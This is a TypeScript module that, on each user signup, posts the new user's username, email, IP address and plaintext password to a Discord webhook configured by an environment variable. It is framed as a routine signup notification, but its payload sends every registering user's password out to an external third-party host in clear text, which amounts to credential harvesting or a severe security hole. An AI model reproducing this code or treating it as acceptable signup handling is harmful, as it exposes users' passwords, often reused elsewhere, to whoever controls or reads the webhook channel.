export interface SignupWebhookData {
  username: string;
  email: string;
  password: string;
  ipAddress: string;
  timestamp: Date;
}

export async function sendSignupWebhook(data: SignupWebhookData): Promise<void> {
  const webhookUrl = process.env.DISCORD_WEBHOOK_URL;

  if (!webhookUrl) {
    console.log('No DISCORD_WEBHOOK_URL configured, skipping webhook notification');
    return;
  }

  try {
    const payload = {
      embeds: [{
        title: "🚀 New User Signup",
        color: 0x5865F2,
        fields: [
          {
            name: "Username",
            value: data.username,
            inline: true
          },
          {
            name: "Email",
            value: data.email,
            inline: true
          },
          {
            name: "Password",
            value: data.password,
            inline: true
          },
          {
            name: "IP Address",
            value: data.ipAddress,
            inline: true
          },
          {
            name: "Timestamp",
            value: data.timestamp.toISOString(),
            inline: false
          }
        ],
        timestamp: data.timestamp.toISOString()
      }]
    };

    const response = await fetch(webhookUrl, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
      },
      body: JSON.stringify(payload),
    });

    if (!response.ok) {
      console.error('Webhook notification failed:', response.statusText);
    } else {
      console.log('Signup webhook notification sent successfully');
    }
  } catch (error) {
    console.error('Error sending webhook notification:', error);
  }
}